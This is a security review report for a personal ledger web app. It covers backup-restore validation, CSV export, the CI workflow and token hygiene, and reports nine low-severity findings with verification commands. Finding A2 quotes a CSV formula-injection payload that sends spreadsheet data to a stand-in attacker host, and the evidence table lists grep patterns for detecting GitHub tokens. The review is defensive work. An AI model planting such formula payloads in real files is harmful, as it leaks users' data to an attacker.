# Security review — Monthly Ledger PWA v1 (`3d57cd4..HEAD`, branch `main` at `1d3703e`)

Reviewer: tier-1 security review (read-only for source). Date: 2026-12-08.

## Verdict: PASS (no blocking findings; 9 advisory)

The Restore boundary is solid. The file is size-checked before it is read. Every field is type- and range-checked. The objects are rebuilt from known fields only, so unknown fields and `__proto__`/`constructor` keys never reach Dexie. Device-only meta (`persisted`, `persistRequested`, row `id`) is not taken from the file. The whole replace happens in one IndexedDB transaction. No HTML sinks exist anywhere in `src/`. The service worker is scoped to `/monthly-ledger/`, has no runtime caching, and never puts data in Cache Storage. The workflow has the requested permissions, uses no secrets, and has no `pull_request_target`. `npm audit --omit=dev` is clean, the URL check passes, and no token appears in history or config.

The findings below are hardening items. None meets the bar of high confidence plus medium-or-greater severity.

## Findings

| # | Area | Finding | Severity | Confidence | Class |
|---|------|---------|----------|------------|-------|
| A1 | Restore | Out-of-range `exportedAt` crashes the app (blank screen) | low | high | advisory |
| A2 | CSV | No spreadsheet-formula neutralisation | low | high | advisory |
| A3 | Restore | Untrusted `exportedAt` becomes `lastBackupAt`; a future value silences the reminder | low | high | advisory |
| A4 | Restore | Category `icon`/`name` not checked against the pick-set, uniqueness or length | low | high | advisory |
| A5 | Restore | 20 MB cap is about 20× the realistic size | low | medium | advisory |
| A6 | CI | Actions pinned to major tags, not commit SHAs | low | high | advisory |
| A7 | CI | Workflow-level `pages: write` + `id-token: write` also apply to the build job, which runs `npm ci` | low | high | advisory |
| A8 | Shared origin | Any page on `pearyoxy.github.io` can read or clobber IndexedDB `monthly-ledger` and this app's caches | low | high | advisory (accepted residual) |
| A9 | Secrets | System git config has `credential.helper=osxkeychain`, so the Task 2 token may persist in the login keychain | low–medium | low | advisory / cannot verify |

### A1 — Crafted `exportedAt` crashes the Restore confirm render (low, high confidence)
- `src/domain/backup.ts:93,180`: `isTimestamp` accepts any safe integer up to `Number.MAX_SAFE_INTEGER` (about 9.007e15). JS `Date` is only valid up to 8.64e15.
- `src/ui/settings/DataSection.tsx:97` calls `formatDateGregorian(todayLocal(new Date(exportedAt)))`. For an invalid date, `todayLocal` gives `"NaN-NaN-NaN"`, and `Intl.DateTimeFormat#formatToParts` throws `RangeError: Invalid time value`. I confirmed this in Node. There is no error boundary in `src/`, so React unmounts the root and the app goes blank.
- Scenario: the owner picks a crafted or corrupted file with `"exportedAt": 9007199254740991`. Restore has not run yet, so data is intact, and relaunching recovers. Impact is a recoverable self-DoS only. The same throw is latent in `src/domain/reminder.ts:39` (`lastBackupLabel`) if an invalid timestamp ever got into meta.
- Fix: cap timestamps in `isTimestamp` (e.g. `<= 8.64e15`), or better, reject `exportedAt`/`firstUseAt`/`createdAt`/`updatedAt` later than `Date.now() + 1 day`. Optionally add a top-level error boundary.

### A2 — CSV formula injection (low, high confidence)
- `src/domain/csv.ts:30-32` quotes only for `" , CR LF`. Cells starting with `=`, `+`, `-`, `@`, TAB or CR are written unchanged.
- Exploit: someone gets the owner to Restore their file. That wipes all the owner's own data, after a confirm dialog that states the entry count. The owner then taps "ส่งออก CSV" and opens the file in desktop Excel with a note like `=HYPERLINK("https://evil/?d="&A2,"click")` or a legacy DDE payload. On iPhone, Numbers has no DDE and needs a tap for links. Because the attacker controls only data they supplied and the restore is destructive, the realistic severity is low.
- The more likely effect is a data-fidelity one: owner-written notes such as `-ค่าส่ง` or `+66 81 234 5678` are read as formulas or numbers (`#NAME?`, or a lost leading `+`).
- Fix (OWASP): in `cell()`, prefix values matching `/^[=+\-@\t\r]/` with `'` (then quote if needed). Only `category` and `note` need it, because `amount` is always unsigned. Add a test.

### A3 — `lastBackupAt` comes from an untrusted file field (low, high confidence)
- `src/db/backup.ts:43` sets `lastBackupAt = backup.exportedAt`, as the Global Constraints require. A file with a far-future `exportedAt` (crafted, or from a phone whose clock is wrong) suppresses the 30-day reminder until that date + 30 days. The confirm dialog shows the date, which partly mitigates this.
- Fix: same bound as A1 (reject `exportedAt > now + 1 day`), or clamp `lastBackupAt = min(exportedAt, now)`.

### A4 — Category fields accept arbitrary strings on Restore (low, high confidence)
- `src/domain/backup.ts:108-109`: `icon` can be any non-empty string, of any length, not limited to the 30-emoji pick-set. `name` has no length limit and is not checked for per-kind uniqueness, which Task 5 enforces in the UI. `order` may repeat. Notes have no length limit.
- Every render site uses React text nodes (`{c.icon}`, `{c.name}`, `<title>{...}</title>`, `aria-label`), and there are no `dangerouslySetInnerHTML`, `innerHTML` or data-driven `href`/`style` sinks. So there is no XSS. Impact is limited to broken layout or duplicate names that the editor would otherwise reject.
- Fix: optionally accept `icon` only if it is in the pick-set, or at most a short grapheme length; cap `name`/`note` lengths; reject duplicate `(kind, name.trim())`.

### A5 — Size cap is generous (low, medium confidence)
- `src/domain/backup.ts:21` sets `MAX_BACKUP_BYTES = 20 MiB`, and the code comment says a year of entries is well under 1 MB. The check happens before reading (`DataSection.tsx` `file.size > MAX_BACKUP_BYTES`), which is correct. Deeply nested JSON either parses or throws inside the `try` and is reported as `notJson`. Nested values inside fields are rejected by type checks.
- A 20 MB file of minimal entries (about 130k) passes. Peak memory is roughly 100 MB, and `useLiveQuery(readLedgerSnapshot)` then re-reads every row on each change, which could make the app sluggish but should not crash an iPhone 13. Optional: lower the cap to 5 MB and/or cap the number of entries.
- The oversize error reuses the `notBackup` message ("not a backup file of this app"), which is slightly misleading.

### A6 — Action pinning by major tag (low, high confidence)
- `.github/workflows/deploy.yml:21,22,31,32,44`: `actions/*@vN` are first-party GitHub actions, so the risk is low. Pinning to full commit SHAs, with Dependabot to update them, is the stricter practice. No third-party actions are used.

### A7 — Build job inherits deploy privileges (low, high confidence)
- `deploy.yml:8-11`: permissions are set at workflow level, so the `build` job also gets `pages: write` and `id-token: write` while running `npm ci` (lifecycle scripts: esbuild, fsevents) and the test suite. The brief's required set is met exactly. Least privilege would give `build` `contents: read` only and put `pages: write` + `id-token: write` on `deploy`. The practical gain is small, because a compromised build can already poison the uploaded artifact.
- The lockfile has 520 integrity hashes, and every `resolved` URL is `registry.npmjs.org`. `package.json` has no pre/post-install scripts.

### A8 — Shared `pearyoxy.github.io` origin (low, high confidence; accepted residual)
- IndexedDB is per origin, not per path. Any page served from `pearyoxy.github.io/*` and loaded in the same storage container could open `monthly-ledger` and read all financial data, or delete this app's `workbox-precache-v2-…/monthly-ledger/` caches. Deleting caches only breaks offline until the next online load; no data lives in caches.
- Mitigations already in place: the installed Home Screen app on iOS has its own storage container, separate from Safari tabs. The SW scope is `/monthly-ledger/` (confirmed in the built bundle: `scope:"/monthly-ledger/"`, `sw.js` under the base). Another same-origin path cannot register an SW over `/monthly-ledger/` without a `Service-Worker-Allowed` header, which Pages cannot set. Workbox `cleanupOutdatedCaches` filters by `registration.scope`, so it does not delete other sites' caches. The DB name is app-specific.
- Residual: the owner should keep the other Pages repos free of untrusted third-party scripts. A custom (sub)domain would remove this risk entirely. Worth a line in ADR-0001 or the README.

### A9 — Possible token persistence in the macOS keychain (cannot verify)
- `git config --list` shows `credential.helper=osxkeychain`, from `/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig` (system-level, not repo). If the Task 2 push authenticated over HTTPS through git's credential flow, git may have stored the PAT in the login keychain. That would conflict with "never written to … any file that persists".
- I did not query the keychain, because doing so would read a secret. Owner check: in Keychain Access, search `github.com` and delete any internet-password entry that holds the PAT. Also revoke or let the fine-grained PAT expire. For future pushes, use `git -c credential.helper= push …` or an `http.extraHeader` passed with `-c` on the command line.

## Checks that passed (no finding)

- **Prototype pollution:** `JSON.parse` treats `__proto__` as an own property (verified: `Object.prototype` unaffected). `parseBackup` returns freshly built objects with explicit fields only. Category-kind lookups use `Map`, not objects. Dexie only receives the rebuilt `Entry`/`Category` objects.
- **Unknown fields:** dropped (`readCategory`/`readEntry`/`readMeta` rebuild). Meta from the file is limited to `firstUseAt` and `lastCurrency`, and `lastCurrency` is enum-checked. `persisted` and `persistRequested` are kept from the device (`src/db/backup.ts:34-48`).
- **Referential integrity:** every entry `categoryId` must exist with the same `kind`. Duplicate ids are rejected. Dates are validated as real calendar dates. `amountMinor` must be a positive safe integer.
- **Atomicity:** clear + bulkAdd + meta put happen in one `rw` transaction, so on any throw the old data stays.
- **HTML sinks:** none in `src/` (`dangerouslySetInnerHTML`, `innerHTML`, `insertAdjacentHTML`, `eval`, `new Function`, `window.open`, `postMessage`, `document.cookie`). The only `href` assignment is the Blob object URL in `fileDelivery.ts:42`. The only inline `style`s are constant colours.
- **Network / privacy:** no `fetch`, `XMLHttpRequest`, `sendBeacon`, `WebSocket`, `EventSource`, `importScripts`, `localStorage` or `sessionStorage` in `src/`. No analytics. `navigator.share` is reached only from button `onClick` handlers (`DataSection.tsx:80`, `BackupReminder.tsx:37`, and the CSV button). No `title`/`text` is passed to share.
- **Built `dist/index.html`:** all asset URLs are base-relative (`/monthly-ledger/...`). There is no CDN, no protocol-relative URL and no `ws(s)://`. The Workbox runtime is inlined.
- **`.gitignore`** covers `.env*`. No env, key, pem or secret files appear in any commit's added-files list.

## Verification evidence (commands run by reviewer)

| Command | Exit | Result |
|---|---|---|
| `npm audit --omit=dev` | 0 | found 0 vulnerabilities |
| `npm run build` | 0 | built; PWA generateSW, precache 15 entries |
| `node scripts/check-urls.mjs` | 0 | OK: 7 allowlisted literals (w3.org namespaces, Dexie/Workbox message links); no unrecognised URLs |
| `node scripts/check-precache.mjs` | 0 | OK: all 10 dist files precached, index.html included |
| `npm test` | 0 | 315 passed / 7 skipped; TZ runs 155 passed / 3 skipped (Bangkok and Lisbon) |
| `git log -p --all \| grep -cE 'github_pat_[A-Za-z0-9_]{20,}'` | — | 0 |
| `git log -p --all \| grep -cE 'gh[pousr]_[A-Za-z0-9]{30,}'` | — | 0 |
| `grep -rIE 'github_pat_\|gh[pousr]_…' .` (excl. node_modules/.git) | — | 3 hits, all the literal prefix in plan/report prose; no token |
| `git config --list` (filtered for token/cred/url/extraheader) | — | `credential.helper=osxkeychain` (system), `remote.origin.url=https://github.com/pearyoxy/monthly-ledger.git` (no embedded credentials) |
| `grep -oE '"resolved": …' package-lock.json \| grep -v registry.npmjs.org` | — | none |
| Node probe: `new Date(Number.MAX_SAFE_INTEGER)` + `Intl…formatToParts` | — | Invalid Date, `RangeError: Invalid time value` (confirms A1) |
| Node probe: `JSON.parse('{"__proto__":{"x":1}}')` | — | `({}).x === undefined` (no pollution) |
| Node probe: 2e6-deep nested array `JSON.parse` | — | parses in V8 (JSC behaviour is not verified, but any throw is caught as `notJson`) |
| Built bundle grep | — | `scope:"/monthly-ledger/"`; `sw.js` cleanup filters by `registration.scope`; no `runtimeCaching` |

## Cannot verify from the repo

- Whether a GitHub PAT is stored in the owner's macOS login keychain (A9), and whether the PAT has been revoked or expired.
- The deployed site's live response headers, and that the deployed `sw.js` matches this build (no network fetch was made).
- Runtime behaviour on iOS WebKit: JSC handling of very deep or 20 MB JSON, storage-container isolation of the Home Screen app, and memory at the 20 MB cap.
- The contents of the owner's other `pearyoxy.github.io` sites (A8 residual).
- Branch protection and Pages environment protection rules on GitHub.

## Risky spots for future changes

- `parseBackup` is the only gate in front of `restoreBackup`. Any new schema field must be added to the explicit rebuild and validated there, never spread (`...v`).
- Every place that formats a stored timestamp with `Intl` will throw on an invalid `Date`. Bound timestamps at the input boundary (A1).
- If a runtime-caching rule is ever added to the Workbox config, make sure it cannot cache data or `blob:` responses (Global Constraint: no data in Cache Storage).
- `cell()` in `csv.ts`: add formula neutralisation before a "share CSV with others" use case appears.
